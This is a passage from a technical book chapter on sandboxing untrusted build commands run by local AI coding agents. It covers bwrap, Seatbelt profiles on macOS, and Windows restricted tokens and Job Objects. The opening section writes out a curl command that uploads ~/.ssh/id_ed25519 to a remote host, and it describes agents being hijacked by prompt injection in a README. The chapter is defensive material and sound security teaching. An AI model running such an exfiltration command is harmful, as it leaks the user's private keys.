# Chapter 5: Cross-Platform Local Process Sandboxes — macOS, Windows, and Lightweight Wrapper Tools

> **Learning objectives for this chapter**
>
> - Dissect the four Linux wrapper tools — `bwrap`, `nsjail`, `Firejail`, and Sandlock — down to the kernel primitives each depends on and the boundary of its capabilities;
> - Write **actually usable** dynamic Seatbelt/SBPL profiles on macOS, and spell out how Seatbelt divides labor with the App Sandbox, Endpoint Security, and Virtualization.framework;
> - Compose equivalent restrictions on Windows from Restricted Tokens, Integrity Levels, Job Objects, and AppContainers, and identify where the three are semantically incommensurable;
> - Design a "platform adaptation layer" across the three platforms, making explicit which abstract capabilities must degrade on which platform, and what is left after the degradation.

## 5.0 Opening: An Untrusted `npm install` Has to Run on the User's Laptop

The scenario is concrete: a local Coding Agent (Claude Code, Codex CLI, and their ilk) runs on the developer's own machine. The user asks it to "fix this build error," so the Agent decides to run `npm install`, `make`, `cargo build`, some `postinstall.sh`. These scripts are still untrusted today — the repo may just have been fed a malicious PR, some package in the dependency tree may just have been taken over, or the Agent itself may have been hit by Indirect Prompt Injection from a single sentence in a README (see Chapter 2).

Running untrusted code server-side makes it easy to do the right thing: MicroVMs, Firecracker, a read-only root filesystem, an egress allowlist — the user is not on that machine, so however harshly you constrain it, they feel nothing. Local is completely different; three hard constraints press in at once:

1. **No root.** The user will not type `sudo` in the install steps for a CLI tool, and will accept a setuid-root helper even less. Every mechanism on the table must therefore work entirely on the unprivileged path.
2. **Can't block the network.** Builds need `pip install`, `npm ci`, `git clone`. A sandbox that disables the network entirely here shoots itself in the foot; but open it fully, and the first thing an injected script does is `curl -T ~/.ssh/id_ed25519 http://…` — Data Exfiltration and dependency downloads share the exact same egress path. That is the hardest contradiction in this chapter.
3. **Can't touch `~/.ssh`, `~/.aws`, or the keychain.** Ambient Authority on a local machine is absurdly dense: an ordinary user process can read every secret in its own home directory by default. What the Agent inherits is **the full identity of a real human user**, and its Blast Radius is that laptop.

And the ammunition the three platforms hand you is completely asymmetric. Linux has the full arsenal from Chapters 3 and 4: inside a User Namespace you get a root out of thin air, so you can `pivot_root` yourself, cover any path with a tmpfs, declare path permissions with Landlock — none of it requires privilege. macOS gives you only Seatbelt, which Apple never intended third parties to use: `/usr/bin/sandbox-exec` and `man 1 sandbox-exec` both exist, but the profile language has not a word of official documentation, and not a single resource-limit primitive. Windows is cruder still: its security model is built around "objects + security descriptors." What you can do is craft a token with a nearly empty identity, lower the integrity level, and wrap a Job Object around it — **but you can't say "forbid reading this path"**; it just asks back: who does the DACL on that path grant?

The true engineering shape of a local Agent sandbox therefore is: **a policy deserves to enter the abstraction layer only if it can still be expressed on the weakest platform; what can't be expressed must be explicitly degraded, and the degradation written into the product copy.** That is the route of this chapter: 5.1 dissects the four Linux wrapper tools; 5.2 and 5.3 dissect the native macOS and Windows mechanisms and their failure modes; 5.4 gives the mapping table; 5.5 presents two wrappers that actually run (the macOS one verified assertion-by-assertion on macOS 26 / Apple Silicon); 5.6 reviews two real, public incidents — both pointing at the same thing: **the paths an Agent can write are its execution entry points.**

## 5.1 Linux: Anatomy of the Unprivileged Wrapper Tools

### 5.1.1 bwrap: Trading the User Namespace for SUID

Bubblewrap (`bwrap`, the engine underneath Flatpak) solves an old problem: `chroot` needs root, `pivot_root(2)` and `mount(2)` need `CAP_SYS_ADMIN` — so on what grounds can an unprivileged user change root?

The answer is the user namespace from Chapter 3: `clone3(2)`/`unshare(2)` with `CLONE_NEWUSER` needs no privilege on most kernels (apart from distro toggles like `kernel.unprivileged_userns_clone` and `kernel.apparmor_restrict_unprivileged_userns`; note that `CAP_USERNS` is not a Linux capability name), and once you are inside the new user namespace, the process holds `CAP_SYS_ADMIN` **inside it**, so mounting, `pivot_root`, `--tmpfs` — it can all be done by yourself. That is where all of bwrap's magic lives: first it builds the namespaces, then assembles the filesystem inside them, and finally `pivot_root`s to an empty tmpfs invisible from the host. **Dropping the SUID bit is not skipping a step; it relocates the question of "who is allowed to build a sandbox" from the kernel into the boundary of the user namespace** — with no privileged code path in the sandbox-building logic, there is no privilege-escalation surface to exploit. Some distributions have offered a setuid install mode as a fallback (for kernels with unprivileged user namespaces disabled), but that shoves the mount logic back into a privileged process — handing the attack surface back to the kernel.

A tour of the flags (the ones a local Agent actually needs; the `bwrap(1)` man page is the only reliable source):

| Flag | Mechanism | Why a local Agent needs it |
| --- | --- | --- |
| `--ro-bind SRC DEST` | Read-only bind mount (`MS_BIND` + remount read-only) | `/usr`, `/lib` visible read-only; more often the pattern is `--ro-bind / /` — bind the whole root read-only in one move, then carve out exceptions |
| `--bind SRC DEST` | Writable bind mount | The single workspace exception: `--bind "$PWD" "$PWD"` |
| `--tmpfs DEST` | Mount an empty tmpfs at DEST | **The right way to mask a path**: cover `$HOME` or `~/.ssh` with an empty directory, leaking not even existence; `--size` can cap it |
| `--dev DEST` | Mount a fresh devtmpfs | Exposes only standard device nodes, avoiding passthrough of `/dev/sda`, `/dev/mem` |
| `--proc DEST` | Mount a fresh procfs | Pairs with the PID namespace; otherwise `/proc` still lists host processes |
| `--unshare-all` | Equivalent to `--unshare-user-try --unshare-ipc --unshare-pid --unshare-net --unshare-uts --unshare-cgroup-try` | Full isolation in one line; repeating `--unshare-user` on its own turns "user namespaces unavailable" into a hard failure instead of a silent downgrade |
| `--share-net` | Undoes the network isolation from a previous `--unshare-all`/`--unshare-net` | The key trade-off: keep the network by default to fetch dependencies, then funnel egress via the proxy from 5.4 |
| `--disable-userns` | Sets `user.max_user_namespaces` to 1 and enters a nested user namespace | Otherwise the "root inside the namespace" in the sandbox can create yet another user namespace, rearrange the filesystem, and mount back whatever you blocked outside |
| `--new-session` | `setsid()`, detach from the controlling terminal | The terminal is an attack surface unique to the local scenario: without detaching you would have to ban `TIOCSTI` via seccomp, or a sandboxed process can inject keystrokes into the user's terminal (the man page calls out CVE-2017-5226 explicitly) |
| `--die-with-parent` | `prctl(PR_SET_PDEATHSIG)` + staged SIGKILL | Kill Switch: if the Agent crashes or the user presses Ctrl-C, no pile of build processes may be left burning CPU in the background |
| `--clearenv` / `--setenv` | Clear and reset the environment (`PWD` excepted) | The parent shell almost always has `AWS_ACCESS_KEY_ID` lying around; not clearing is the same as injecting credentials into the sandbox |
| `--chdir` / `--hostname` | `chdir(2)` / UTS hostname | Stable expectations; tool behavior shouldn't drift with the host hostname |
| `--seccomp FD` / `--add-seccomp-fd FD` | Load a precompiled cBPF program | bwrap ships no seccomp **policy**, only an entry point; the caller compiles the policy (see Chapter 4) |
| `--json-status-fd FD` | One JSON object per line: `child-pid` + namespace IDs, then `exit-code` on exit | The proper channel for an Agent harness to get the child's identity and exit code, instead of guessing the pid |

The full command (spelling out "workspace writable, everything else read-only, home directory invisible, terminal detached"):

```bash
bwrap \
  --ro-bind / / \
  --dev /dev --proc /proc \
  --tmpfs /tmp --tmpfs /var/tmp \
  --tmpfs "$HOME" \
  --bind "$PWD" "$PWD" \
  --unshare-all --unshare-user --share-net \
  --disable-userns --hostname sandbox \
  --new-session --die-with-parent \
  --clearenv --setenv HOME "$PWD/.sandbox-home" --setenv PATH "$PATH" \
  --chdir "$PWD" \
  -- npm ci
```

Order matters: bwrap applies mounts strictly in command-line order, so `--tmpfs "$HOME"` must come **before** `--bind "$PWD" "$PWD"` — otherwise, when the workspace itself lives under the home directory, you bind the workspace first, then cover its parent with a tmpfs, and the workspace vanishes. Also, after `--clearenv` you must pass `--setenv PATH` explicitly, or you cannot even find `npm`.

Three boundary conditions that are easy to miss:

- **bwrap does no resource limiting.** It never touches cgroup v2's `memory.max`/`pids.max`. In practice, wrap it in `systemd-run --user --scope -p MemoryMax=1G -p TasksMax=128 -p CPUQuota=200%`, or write the cgroup yourself (see Chapter 3).
- **`--dev /dev` fails where devtmpfs is unavailable (inside some containers);** the fallback is `--dev-bind /dev /dev`, but that passes device nodes straight through — an explicit capability downgrade.
- **Distro toggles can switch this whole mechanism off outright.** Ubuntu 24.04 defaults to `kernel.apparmor_restrict_unprivileged_userns=1`, allowing only programs with an AppArmor profile to create unprivileged user namespaces; Debian-line distros carry the historical baggage of `kernel.unprivileged_userns_clone`. A local Agent on such a machine either ships an AppArmor profile with the package or, in its startup self-check, reports clearly "sandbox unavailable on this platform" and refuses to continue insecurely — **silent degradation is worse than no sandbox at all**.

### 5.1.2 nsjail, Firejail, Sandlock: Three Wrapper Philosophies

**nsjail** (Google, open source) takes the "config-driven, one-shot sandbox" route: a single `--config x.cfg` (Protocol Buffers text format) declares the mount table, namespaces, `rlimit`s, cgroup controllers, network, and seccomp policy, and the process is disposable once it finishes. Its README describes the typical use as "sandboxing compilation/testing steps (`cc`/`as`) with another binary"; publicly it is a regular on CTF platforms and fuzzing infrastructure — workloads highly isomorphic to this chapter's Agent: untrusted, short-lived, and needing resource limits. The price: the policy is an external cfg file, network namespaces need extra cooperation such as `net.ipv4.ping_group_range`, and "generate a policy per workspace on the fly" is less ergonomic than with bwrap.

**Firejail** takes the "desktop application profile" route: `firejail firefox` reads `/etc/firejail/firefox.profile` and `~/.config/firejail/firefox.profile`, gives you a blank home directory via `--private`, isolates via a network namespace with a default route, enables seccomp by default, and offers coarse limits with `--cpu/--memory/--timeout`. Its product assumption is "I know which application I am going to run," and historically it installed setuid-root by default. Both facts disqualify it for a local Agent: the commands to run are arbitrary combinations that cannot be profiled in advance, and setuid is off the table.

**Sandlock** (Rust, the Multikernel project, Apache-2.0) represents the new-generation paradigm: **a declarative policy object + best-effort kernel enforcement + a user-space supervisor as backstop**. Filesystem and network rules are pushed down into Landlock wherever possible (adjudicated at each individual access, immune to TOCTOU); syscalls go to a default blacklist + `seccomp-bpf`; only decisions Landlock cannot express (destination IP, HTTP path) reach the resident supervisor for adjudication over seccomp User-Notification (see Chapter 4). The CLI, TOML profile, and Rust/Python/Go SDKs are four spellings of the same policy object:

```bash
# Read-only system dirs, writable workspace, allowlist for port-443 egress, limits 512M / 20 processes / 30 seconds
sandlock run -r /usr -r /lib -r /etc -w "$PWD" --max-disk 2G \
  --net-allow ':443' --net-deny 10.0.0.0/8 \
  -m 512M -P 20 -t 30 -- npm ci

# Reverse policy generation: observe a real build first, then bake it into a profile
sandlock learn --collapse -o build.toml -- npm ci
```

The `learn` subcommand is noteworthy: it turns "the profile is incomplete" from a defect into an engineering process (run once, observe the real access set, generate the policy from it). The price is that its full capability depends on a fairly recent Landlock ABI (officially, Linux 6.12 onward is the first strictly-supported tier), and its default shape carries a resident supervisor process — which lands in the TCB itself, so something like `--no-supervisor` is needed to keep it contained.

| Dimension | bwrap | nsjail | Firejail | Sandlock |
| --- | --- | --- | --- | --- |
| Core primitives | user/mount/pid/net namespaces + bind/tmpfs | same, plus configuration | namespaces + bind + application profiles | Landlock + seccomp-bpf + seccomp user-notify |
| Needs root | No (requires unprivileged userns availability) | No (some network configuration needs cooperation) | Historically setuid-root by default | No |
| Path policy expression | mount view (tmpfs over the top) | mount view | mount view (pre-authored profile) | per-access kernel decisions (allow and deny alike) |
| seccomp policy | None (bring your own via `--seccomp FD`) | built-in, configurable | on by default | built-in default blacklist |
| Resource limits | ✗ (bring your own cgroup) | rlimit + cgroup controllers | `--cpu/--memory/--timeout` | `--max-memory/-P/--cpu/--max-disk/--timeout` |
| Dynamic-policy friendliness | High (assembled on the command line) | Medium (external cfg) | Low (application profiles) | High (CLI/TOML/SDK isomorphic) |
| Typical workloads | Flatpak, local Agent wrapping | one-shot builds/tests, fuzzing, CTF | desktop application isolation | AI Agents, CI, per-request execution |
| Primary failure mode | gaps in the view (`/proc`, devices, nested userns) | config drift, overly broad policy | pre-authored profile mismatching the real workload | depends on new kernel ABIs; supervisor joins the TCB |

**Conclusion**: choosing bwrap as the default implementation for a local Coding Agent is an engineering judgment, not an emotional one — dynamic assembly, zero configuration, purely unprivileged, ten years of Flatpak production use; but you must supply your own cgroup limits and seccomp policy, or all you have is "a very clean filesystem view with the entire syscall surface naked."

## 5.2 macOS: Seatbelt, the App Sandbox, and the MAC Layer Nobody Documented

### 5.2.1 sandbox-exec and SBPL

On macOS, the only mechanism that can temporarily wrap an arbitrary command is `/usr/bin/sandbox-exec`. Its position is awkward: Apple has never publicly supported SBPL (Sandbox Profile Language) for third-party use — `man 1 sandbox-exec` exists but says not a word about the syntax, and the public API `sandbox_init(3)` accepts only Apple's built-in profile names and a handful of capability switches; yet from browsers to office suites to today's local Agents, nearly every product that needs to constrain a child process on a user's machine uses it. That means: **no compatibility promise, syntax that drifts with OS versions, and no support ticket to file when it breaks.** This is a fact that belongs on the selection risk list, not a technical detail.

SBPL is an S-expression language. A usable minimal profile, line by line (the script in 5.5 of this chapter generates exactly its parameterized version):

```commonlisp
(version 1)                     ; language version, must be the first line; without it the profile parses in legacy mode
(allow default)                 ; skeleton: anything this profile does not match is allowed

;; Mask reads of sensitive paths. macOS compares paths after symlink resolution,
;; so paths under /tmp must be written as /private/tmp, and they must be real, resolved absolute paths
(deny file-read*  (regex #"^/Users/dev/\.ssh(/|$)"))
(deny file-write* (regex #"^/Users/dev/\.ssh(/|$)"))

;; Write funnel: forbid creating new files outside the workspace (existing nodes like /dev/null are preserved)
(deny file-write-create (require-not (subpath "/Users/dev/proj")))

;; Network: deny everything by default, allow only the local proxy port (details in 5.4)
(deny network* (require-not (remote tcp "localhost:8080")))
```

- **Operations** carry wildcard suffixes: `file-read*` covers `file-read-data`/`file-read-metadata`/`file-read-xattr`, `file-write*` covers `file-write-create`/`-data`/`-mode`/`-setugid`; there are also `process-exec*`, `process-fork`, `process-info*`, `file-map-*`, `mach-lookup`, `ipc-posix-shm`, `sysctl-read`, `iokit-open`, `signal`, `network-outbound/-inbound/-bind`, and more.
- **Filters** are path/target matchers: `literal` (exact), `subpath` (directory prefix), `prefix` (string prefix), `regex #"…"` (regular expression), `device`, `remote tcp "host:port"` (network remote; the hostname accepts only `*` or `localhost` — writing `127.0.0.1` fails immediately with `host must be * or localhost in network address`, verified in practice), with combinators `require-all`/`require-any`/`require-not`.
- **`allow default` vs `deny default`** sets the action to take when no rule in this profile matches; pick one of the two — mixing them is meaningless.

**There is a pitfall here that only hands-on testing reveals, and it is far more mundane than "some filter form does not work": path canonicalization.** Rerunning every rule from this chapter's script one by one on macOS (Apple Silicon, `/usr/bin/sandbox-exec`), we found that under an `allow default` skeleton the `subpath`, `literal`, `regex`, and `require-any` filters **all** trigger deny correctly — provided the object is the canonical path after symlink resolution: `(deny file-read* (subpath "/private/etc/hosts"))`, `(literal "/private/etc/hosts")`, `(regex #"^/private/etc/hosts$")`, and `(require-any (subpath "/private/etc/hosts") (subpath "/etc/hosts"))` all returned `Operation not permitted` in testing. What genuinely "does not work" are non-canonical paths: `/etc` is a symlink to `/private/etc`, so `(subpath "/etc/hosts")` (same with `literal` or `regex`) fails to match the object the MAC layer actually compares, and `cat /etc/hosts` still succeeds. In other words, the rule hammered home at the start of this section — "MAC compares the path after symlink resolution" — is the only variable here; the filter form is simply irrelevant. Two more pieces of folklore to correct: `(deny … (with report) …)` fails to parse for any deny action (`report modifier does not apply to deny action`) — there is no such thing as "works when added to `subpath`, only errors when added to `file-write*`"; a deny wrapped in `require-any`/`require-all` executes as normal. **The only workable discipline, then, is this: resolve every path to its canonical absolute form with `pwd -P` before generating the profile (which is exactly what `real_partial` in this chapter's script does), and after that choose filter forms freely by semantics — `subpath` to mask a subtree, `literal` to block a single file, and combinations like `(deny file-write-create (require-not (subpath W)))` are entirely usable.**

This empirical finding is itself one of the chapter's arguments: **a profile is code, and undocumented code must be pinned down by tests.**

### 5.2.2 Under the Hood: TrustedBSD MAC and sandboxd

Seatbelt is a policy module on the kernel's TrustedBSD MAC (Mandatory Access Control) framework: the policy hooks in as `mac_policy_ops` on vnode, vnode-label, process, signal, iokit, and other hooks, and the checks happen inside the VFS and IPC paths (rather than via user-space interception like ptrace), which means **it cannot be bypassed by the sandboxed process, nor by any `LD_PRELOAD`-style trick — but the decisions are made on *names* (paths and Mach service names), not on capability handles.** That is the counter-example for this book's second through-line: Seatbelt still lives in the paradigm of "judge access by name," while Landlock and WASI's Preopened Directory have already moved to "hold a handle to access" (see Chapters 4 and 13).

Failure modes and attack surface, ordered by the real risk to a local Agent:

- **Profile compilation and violation adjudication involve `sandboxd`**; violations appear in the unified log as `Sandbox: <proc>(<pid>) deny(1) file-read-data <path>`, and the application receives `EPERM` (`Operation not permitted`). That log is the only reliable channel for debugging a profile (`log stream --predicate 'eventMessage CONTAINS "deny"'`).
- **A denied read leaks existence.** macOS gives you `EPERM` ("we know it's there and won't let you read it"), while Linux masking with a tmpfs gives `ENOENT` ("pretend it isn't there") — the same abstract capability with two observable behaviors, and the difference directly changes how sandboxed programs (and attackers) behave.
- **Beyond existence there are symlinks.** The MAC vnode-level check acts on the resolved object, so "dropping a symlink to `~/.ssh/authorized_keys` inside the workspace" does not hand over a free write; but writable directory entries, permission bits, and file contents inside the workspace remain attack surface. Resolve every path with `pwd -P` when generating the profile; do not bet semantics on the kernel.
- **The allowlist skeleton is very hard to get right.** Switch to `(deny default)` and `/bin/sh` may fail to start at all: you need `process-exec`, `process-fork`, `sysctl-read`, several `mach-lookup`s, `ipc-posix-shm`, `file-map-*`, plus a pass for wherever the dyld shared cache lives (on modern macOS that is under `/System/Volumes/Preboot/Cryptexes/OS/…`, so opening only `/System/Library` hits a wall). That is exactly why local Agents almost universally choose "default allow + surgical denies" — **the security lost on that axis must be bought back elsewhere (egress funneling + human confirmation of writes).**
- **No resource primitives at all.** Seatbelt does not care about memory, CPU, or process count. The only tools are the `setrlimit(2)` family (`RLIMIT_AS`, `RLIMIT_NPROC`, `RLIMIT_CPU`), which are **per-process** and do not aggregate across the process tree — a build that forks dozens of short-lived children can still drag the machine to its knees.

### 5.2.3 Dividing Labor: App Sandbox, TCC, Endpoint Security, Virtualization.framework

**App Sandbox + Entitlements** is built for "packaged, store-shelf GUI apps": `com.apple.security.app-sandbox` turns the sandbox on, and capability bits (entitlements) such as `com.apple.security.network.client`, `com.apple.security.files.user-selected.read-only`, and `com.apple.security.temporary-exception.files.home-relative-path.read-only` are declared in the signature, verified by `amfid`/the kernel, and translated into a Seatbelt profile. It has no direct use for this chapter's scenario: you cannot use it to wrap an arbitrary shell command, and its granularity is "the application," not "one execution." **But its capability-bit idea is worth stealing**: write down "what this execution needs" as a signed, fixed-origin declaration rather than string concatenation scattered across the codebase.

**TCC (Transparency, Consent and Control)** is a second gate, orthogonal to the sandbox: Desktop/Documents/Downloads, the keychain, Contacts, the microphone, and so on are decided by `tccd` against the *responsible process* and recorded in TCC.db. Two consequences you must know: first, a Seatbelt pass does not imply user consent; second, **TCC's decision walks up the "responsibility chain," so permissions the Agent already holds are handed free to every child process it spawns** — early rootless malware like FruitFly worked precisely by invoking the system's `osascript` to borrow permissions along the responsibility chain. So if the local Agent holds Full Disk Access, isolation from untrusted build scripts rests solely on Seatbelt and the write funnel; TCC will not help you here.

**The Endpoint Security framework (ESF)** is the right place for "who observes and blocks the whole system," and the foundation of EDR products; introduced in macOS 10.15. The client is a System Extension, requiring the `com.apple.developer.endpoint-security.client` entitlement, Apple-side approval, and the user's go-ahead in Privacy & Security; in code, `es_new_client()` creates the client and `es_subscribe()` subscribes to events, which come in two classes — `ES_EVENT_TYPE_NOTIFY_*` is notification only, while `ES_EVENT_TYPE_AUTH_*` must be answered, and replying `ES_AUTH_RESULT_ALLOW/DENY` via `es_respond_auth_result()` **is the block**. Process identity in the messages is an `audit_token_t` (an OpenBSM audit token, converted with `audit_token_to_pid()`), which is also why any trustworthy audit trail on macOS must go through audit semantics rather than bare pids. Its value to a local Agent is a host-side Audit Trail and "a second pair of eyes outside the Agent" (echoing Chapter 18); the cost is the signing and approval gauntlet, system-level trust spending, and the availability risk that an AUTH event times out into its default action. Positioning: **use it for observation and forensics; isolation through it is too heavy.**

**Virtualization.framework** (macOS 11 onward) is the strong-isolation fallback: `VZVirtualMachineConfiguration` + Hypervisor.framework boots a real guest with an EL2 boundary, and the `VZVirtioNetworkDeviceAttachment` family offers NAT (`VZNATNetworkDeviceAttachment`), bridging (`VZBridgedNetworkDeviceAttachment`), or handing a socket file descriptor straight to virtio-net (`VZFileHandleNetworkDeviceAttachment`) — the last one being exactly the hook for funneling guest egress into a host-controlled channel: either one of vmnet.framework's modes, or a host-side Network Extension creating a utun whose fd is passed in. Red Hat's `vfkit` is precisely this as a command-line VMM (virtio-fs to share the workspace, vsock for the control channel; used by the Podman/CodeReady toolchains). **One-line positioning: when your threat model includes "what is running locally might be a targeted 0day," Seatbelt will not stop it and Virtualization.framework will; the price is a cold start and the semantic losses of a workspace mount (see Chapter 14 for the virtio-fs traps).**

```d2
# macOS Seatbelt sandbox architecture
direction: down

U: User terminal\nIDE
A: Local agent\nTCC-granted

seatbelt: Seatbelt sandbox {
  style.stroke: "#2563EB"
  style.stroke-dash: 4
  style.stroke-width: 2
  H: sandbox-exec\nchild process
  B: Untrusted build script
}

MAC: TrustedBSD MAC
K: XNU kernel
TCC: tccd
esvz: ES extension / VZ fallback

U -> A
A -> seatbelt.H: SBPL
seatbelt.H -> seatbelt.B
seatbelt.B -> MAC: syscall
MAC -> K: deny EPERM/log
A -> TCC: TCC decision
TCC -> K
A -> esvz: Move into guest
esvz -> K: ES/vsock
```

| Mechanism | Can wrap an arbitrary command ad hoc | Granularity | Requires signing/approval | Resource limits | Positioning for a local Agent |
| --- | --- | --- | --- | --- | --- |
| Seatbelt / `sandbox-exec` | ✅ | paths + Mach services + network | ❌ | ❌ | primary isolation layer (default allow + surgical denies) |
| App Sandbox / Entitlements | ❌ (packaged apps only) | application + capability bits | ✅ (signing/notarization) | ❌ | steal its capability-bit declaration idea |
| TCC | ❌ | user data classes | ✅ (user approval) | ❌ | orthogonal to the sandbox; mind responsibility-chain inheritance |
| Endpoint Security | ❌ (system-level observer) | event types | ✅ (Apple + user + system extension) | ❌ | audit trail and last-resort blocking |
| Virtualization.framework | ✅ (moves the whole run into a guest) | virtual machine | ❌ (usable locally) | ✅ (vCPU/memory quotas) | fallback for high-value targets / untrusted-0day scenarios |

## 5.3 Windows: Identity, Integrity, and the Process Tree

### 5.3.1 Integrity Levels: The One Layer That Feels Like MAC

Integrity levels are the closest thing Windows has to mandatory access control (since Vista), implemented as a label on the special SID prefix `S-1-16-<rid>`; on the object side, the security descriptor carries an integrity-level ACE and can tighten direction with `SE_GROUP_POLICY_READ_UP`/`WRITE_UP`/`EXECUTE_UP`. The default semantics are **low integrity can read up but not write up** (UIPI, User Interface Privilege Isolation, applies the same rules to cross-process window messages).

| Integrity level | SID | Typical home | Writable locations |
| --- | --- | --- | --- |
| System | `S-1-16-16384` | system services | nearly everything |
| High | `S-1-16-12288` | elevated administrator processes | user-writable places + parts of the system area |
| Medium | `S-1-16-8192` | ordinary desktop apps (including the Agent's main process) | the user profile (subject to ACLs) |
| Low | `S-1-16-4096` | IE Protected Mode, Chromium GPU processes | `%LOCALAPPDATA%\Low`, `HKCU\Software\AppDataLow` |
| Untrusted | `S-1-16-0` | Chromium renderer processes | only what explicitly grants it |

Self-checks and settings from the command line (for `icacls` labels on directories you need the `(OI)(CI)` inheritance flags):

```powershell
# Check the integrity level of the current logon token
whoami /groups | Select-String "Mandatory"

# Label a directory Low integrity ((OI)(CI) = object + container inherit), then verify a Low-IL process cannot write into it
icacls C:\work\proj /setintegritylevel (OI)(CI)L

# Grant one AppContainer read/write on a directory (SID: see 5.3.3)
icacls C:\work\proj /grant *S-1-15-2-<hash>:(OI)(CI)(RX,W)
```

The key limitation, said plainly: **integrity levels police only the write direction** (under the default policy `NO_READ_UP` is not set), so "forbid reading `~/.ssh`" simply does not exist at this layer; labeling a sensitive directory High blocks only the Agent main process's (Medium) **writes** (write-up) — reads are not blocked: low integrity can still read high-integrity objects. To actually block reads you must combine object ACLs, or explicitly enable `NO_READ_UP` on the token (as Chromium's `HardenTokenIntegrityLevelPolicy` does), otherwise the collateral damage will not match what you expected.

### 5.3.2 Restricted Tokens and Job Objects

`CreateRestrictedToken()` produces a token whose identity has been **narrowed**, with three groups of switches: `DISABLE_MAX_PRIVILEGE` sheds most privileges; `LUA_TOKEN` makes a process originally launched with a full administrator token fall back to the standard-user view; what actually decides the outcome of an access check is the **restricted SID list** — write-class rights pass only if a SID appears in **both** the token's enabled group list **and** the restricted SID list, so putting in a SID no user ever holds (the classic choice is the Restricted Code SID `S-1-5-12` (Restricted Code; Chromium's `WellKnownSid::kRestricted` is exactly this one — do not confuse it with Terminal Service users `S-1-5-13`, since an RDP logon token may actually carry the latter), or, as in Chromium's harshest tier, `S-1-0-0`/World) zeroes out write access entirely; the `WRITE_RESTRICTED` flag applies that dual-list rule to writes only, leaving reads alone. The other, easier spelling marks SIDs **deny-only**: in access checks they can only veto, never grant.

Chromium's Windows sandbox is the best textbook for this machinery. It states explicitly: user-mode only, no kernel driver, no administrator. The core is a four-part combination: restricted token + Job Object + separate Desktop + integrity level. The harshest token looks like this (per its documentation): in the normal groups keep only the Logon SID, everything else goes deny-only; the restricted group is `S-1-0-0`; privileges empty; integrity level `S-1-16-0` (Untrusted). Its `TokenLevel` enum gives the loose-to-tight ladder (`USER_UNPROTECTED` → `USER_RESTRICTED_SAME_ACCESS` → `USER_RESTRICTED_NON_ADMIN` → `USER_INTERACTIVE` → `USER_LIMITED` → `USER_LOCKDOWN`), and `JobLevel` has four tiers (`kUnprotected`→`kLockdown`). Two details are especially worth stealing into a local Agent:

- **Two-stage bootstrap (`LowerToken()`)**: the process starts with a wider "initial token" (an impersonation token hung on the main thread) so the loader and the CRT can read whatever they need to read; once `main()` finishes initializing, it calls `LowerToken()` to downgrade permanently to the lockdown token — the documentation even warns specifically that every sensitive handle obtained with the initial token must be closed before the downgrade, because **a leaked handle is an escape channel**. Any "assemble first, tighten later" implementation hits the same problem.
- **The token's default DACL propagates to objects the process creates.** Chromium therefore locks down the default DACL as well. Firefox's content process fell exactly here years ago: its default DACL was configured too permissively, letting sandboxed processes create objects that could be abused — CVE-2020-12388 (Project Zero has the full write-up).

The Job Object is Windows's only clean **process-tree** primitive; semantically it stands in for the union of Linux's pid namespace + cgroups (but weaker):

```c
/* restricted_probe.c — minimal experiment: restricted token + Job Object
 * Target: Windows 10+; build: cl restricted_probe.c advapi32.lib user32.lib
 * or MinGW: gcc restricted_probe.c -ladvapi32 -o restricted_probe.exe
 * Privileges: unprivileged is enough (lowering your own integrity level needs no SeTcbPrivilege)
 */
#include <windows.h>
#include <stdio.h>

static void die(const char *what) { fprintf(stderr, "%s: %lu\n", what, GetLastError()); exit(1); }

int main(void) {
    HANDLE tok = NULL, restricted = NULL, job = NULL;
    PSID restricted_sid = NULL, low_label = NULL;

    if (!OpenProcessToken(GetCurrentProcess(),
                          TOKEN_DUPLICATE | TOKEN_QUERY | TOKEN_ADJUST_DEFAULT | TOKEN_ADJUST_GROUPS,
                          &tok)) die("OpenProcessToken");

    /* 1) Restricted SID: no object DACL will grant it access => write access effectively zeroed */
    if (!ConvertStringSidToSidA("S-1-5-12", &restricted_sid)) die("ConvertStringSidToSidA");
    SID_AND_ATTRIBUTES sa = { restricted_sid, 0 };
    if (!CreateRestrictedToken(tok, DISABLE_MAX_PRIVILEGE | WRITE_RESTRICTED,
                               0, NULL, 0, NULL, 1, &sa, &restricted))
        die("CreateRestrictedToken");

    /* 2) Drop the integrity level to Low: S-1-16-4096 */
    if (!ConvertStringSidToSidA("S-1-16-4096", &low_label)) die("low label sid");
    TOKEN_MANDATORY_LABEL tml = { { low_label, SE_GROUP_INTEGRITY } };
    if (!SetTokenInformation(restricted, TokenIntegrityLevel, &tml, sizeof(tml)))
        die("SetTokenInformation");

    /* 3) Apply the downgrade to this process (must complete before any CreateProcess) */
    if (!SetThreadToken(NULL, restricted)) die("SetThreadToken");

    /* 4) Job Object: limits + kill switch; takes effect only once a process is actually assigned to the Job */
    job = CreateJobObjectA(NULL, NULL);
    if (!job) die("CreateJobObjectA");
    JOBOBJECT_EXTENDED_LIMIT_INFORMATION jel = {0};
    jel.BasicLimitInformation.LimitFlags =
        JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE | JOB_OBJECT_LIMIT_ACTIVE_PROCESS |
        JOB_OBJECT_LIMIT_PROCESS_MEMORY;
    jel.BasicLimitInformation.ActiveProcessLimit = 32;
    jel.ProcessMemoryLimit = 512u << 20;
    if (!SetInformationJobObject(job, JobObjectExtendedLimitInformation, &jel, sizeof(jel)))
        die("SetInformationJobObject");
    /* Critical: CreateJobObject + SetInformationJobObject without AssignProcessToJobObject leaves
       the Job with zero processes — the limits and KILL_ON_JOB_CLOSE are all talk. Once the current
       process is assigned to the Job, every child it later spawns via CreateProcess inherits into the same Job.*/
    if (!AssignProcessToJobObject(job, GetCurrentProcess()))
        die("AssignProcessToJobObject");

    /* Measured: whoami /groups shows "No privileges" and the restricted groups;
       type %USERPROFILE%\.ssh\id_ed25519 still succeeds — restricted tokens do not do read masking.*/
    system("whoami /groups");
    CloseHandle(job);   /* KILL_ON_JOB_CLOSE: when the last handle to the Job closes, every process in the tree dies with it */
    return 0;
}
```

